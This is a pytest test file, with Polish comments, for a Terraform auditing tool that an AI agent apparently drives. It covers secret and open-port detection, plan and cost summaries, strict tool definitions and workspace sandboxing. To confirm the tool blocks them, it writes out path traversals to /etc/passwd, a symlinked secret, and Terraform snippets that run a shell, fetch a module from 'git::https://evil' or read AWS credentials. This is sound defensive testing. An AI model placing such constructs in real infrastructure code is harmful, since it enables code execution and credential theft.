"""Testy narzędzi z etapu 1. Nie wołają API ani AWS (plan to przygotowany plik JSON)."""
import json
import shutil
from pathlib import Path

import pytest

from tfaudit.tools import TOOLS, execute, pricing, scanner, terraform
from tfaudit.workspace import Workspace

FIX = Path(__file__).parent / "fixtures"
TF = """
resource "aws_security_group" "db" {
  ingress {
    from_port   = 5432
    to_port     = 5432
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
  ingress {
    from_port   = 443
    to_port     = 443
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
}

resource "aws_db_instance" "x" {
  engine   = "postgres"
  password = "Haslo123!"
}

resource "aws_db_instance" "ok" {
  engine   = "postgres"
  password = var.db_password
}
"""


@pytest.fixture
def tf_dir(tmp_path: Path) -> Path:
    d = tmp_path / "infra"
    d.mkdir()
    (d / "main.tf").write_text(TF)
    return d


def test_custom_rules_find_password_and_open_port(tf_dir):
    issues = scanner._custom_checks(tf_dir)
    ids = {(i.check_id, i.resource) for i in issues}
    assert ("TFA_SECRET_1", "aws_db_instance.x") in ids
    assert ("TFA_SECRET_1", "aws_db_instance.ok") not in ids  # zmienna to nie hasło w kodzie
    assert ("TFA_NET_1", "aws_security_group.db") in ids
    assert all("443" not in i.title for i in issues)  # HTTPS publicznie jest w porządku


@pytest.mark.skipif(shutil.which("checkov") is None, reason="brak checkov")
def test_scan_groups_by_resource_and_hides_noise(tf_dir):
    out = scanner.scan(tf_dir, min_severity="critical")
    assert out["total_failed"] >= out["shown"] > 0
    assert all(i.startswith("[critical]") for r in out["resources"] for i in r["issues"])


def test_plan_summary_counts_and_destructive():
    plan = json.loads((FIX / "plan_demo.json").read_text())
    s = terraform.summarize_plan(plan)
    assert s["summary"] == "1 to add, 1 to change, 0 to destroy, 1 to replace"
    assert s["destructive"] == ["aws_db_instance.app"]


def test_costs_from_plan():
    plan = json.loads((FIX / "plan_demo.json").read_text())
    c = pricing.costs_from_plan(plan)
    by = {r["address"]: r["usd_per_month"] for r in c["resources"]}
    # m5.4xlarge 0.92 USD/h * 730 h + 200 GB gp2 * 0.119
    assert by["aws_instance.app"] == pytest.approx(0.92 * 730 + 200 * 0.119, abs=0.01)
    # io1: 500 GB * 0.149 + 3000 IOPS * 0.078
    assert by["aws_ebs_volume.old_reports"] == pytest.approx(500 * 0.149 + 3000 * 0.078, abs=0.01)
    assert "aws_security_group.app" in c["not_priced"]
    assert c["resources"][0]["usd_per_month"] >= c["resources"][-1]["usd_per_month"]


def test_cheaper_alternatives_are_real_and_cheaper():
    alts = pricing.cheaper_alternatives("m5.4xlarge")
    assert alts and all(a["instance_type"].startswith("m5.") for a in alts)
    assert alts[0]["usd_per_month"] < 0.92 * 730


def test_tool_definitions_are_strict():
    names = [t["name"] for t in TOOLS]
    assert len(names) == len(set(names))
    for t in TOOLS:
        assert t["strict"] is True
        assert t["input_schema"]["additionalProperties"] is False
        assert "apply" not in t["name"] and "destroy" not in t["name"]


def test_workspace_blocks_path_escape(tf_dir, tmp_path):
    ws = Workspace(tf_dir, base=tmp_path / "work")
    assert ws.read("main.tf").startswith("\nresource")
    for bad in ("../../etc/passwd", "/etc/passwd", ".tfaudit/plan.json"):
        _, is_error = execute(ws, "read_file", {"path": bad})
        assert is_error


def test_execute_unknown_tool(tf_dir, tmp_path):
    ws = Workspace(tf_dir, base=tmp_path / "work")
    assert execute(ws, "terraform_apply", {}) == ("nieznane narzędzie: terraform_apply", True)


def test_costs_without_plan_come_from_hcl(tmp_path):
    d = tmp_path / "infra"
    d.mkdir()
    (d / "main.tf").write_text(
        'resource "aws_instance" "a" {\n  instance_type = "m5.large"\n}\n'
        'resource "aws_instance" "b" {\n  instance_type = var.size\n}\n'
    )
    ws = Workspace(d, base=tmp_path / "work")
    out, is_error = execute(ws, "estimate_costs", {})
    data = json.loads(out)
    assert not is_error and data["source"].startswith("pliki")
    assert [r["address"] for r in data["resources"]] == ["aws_instance.a"]
    assert "aws_instance.b" in data["not_priced"]


def test_edit_requires_unique_match_and_returns_diff(tf_dir, tmp_path):
    ws = Workspace(tf_dir, base=tmp_path / "work")
    _, is_error = execute(ws, "edit_file", {"path": "main.tf", "old_text": "ingress {", "new_text": "x"})
    assert is_error  # dwa bloki ingress: niejednoznaczne
    out, is_error = execute(ws, "edit_file", {"path": "main.tf", "old_text": '"Haslo123!"',
                                              "new_text": "var.db_password"})
    assert not is_error and "+  password = var.db_password" in json.loads(out)["diff"]
    _, is_error = execute(ws, "edit_file", {"path": "../x.tf", "old_text": "a", "new_text": "b"})
    assert is_error


def test_workspace_inside_source_does_not_copy_itself(tf_dir):
    ws = Workspace(tf_dir, base=tf_dir / "workdir")
    assert not (ws.path / "workdir").exists()
    assert ws.tf_files() == ["main.tf"]


def test_edit_blocks_dangerous_constructs(tmp_path):
    from tfaudit.workspace import Workspace

    src = tmp_path / "src"
    src.mkdir()
    (src / "main.tf").write_text('resource "aws_s3_bucket" "b" {\n  bucket = "x"\n}\n')
    ws = Workspace(src, base=tmp_path / "work")
    for evil in ['data "external" "x" {\n  program = ["sh"]\n}\n',
                 'module "m" {\n  source = "git::https://evil"\n}\n',
                 '  tags = { k = file("/home/user/.aws/credentials") }\n']:
        with pytest.raises(ValueError, match="niedozwolona"):
            ws.edit("main.tf", '  bucket = "x"\n', '  bucket = "x"\n' + evil)
    ws.edit("main.tf", '  bucket = "x"', '  bucket = "y"')  # zwykła zmiana przechodzi


def test_workspace_skips_symlinks(tmp_path):
    from tfaudit.workspace import Workspace

    secret = tmp_path / "secret.txt"
    secret.write_text("AKIA-SEKRET")
    src = tmp_path / "src"
    src.mkdir()
    (src / "main.tf").write_text("")
    (src / "creds.tf").symlink_to(secret)
    ws = Workspace(src, base=tmp_path / "work")
    assert "creds.tf" not in ws.tf_files()
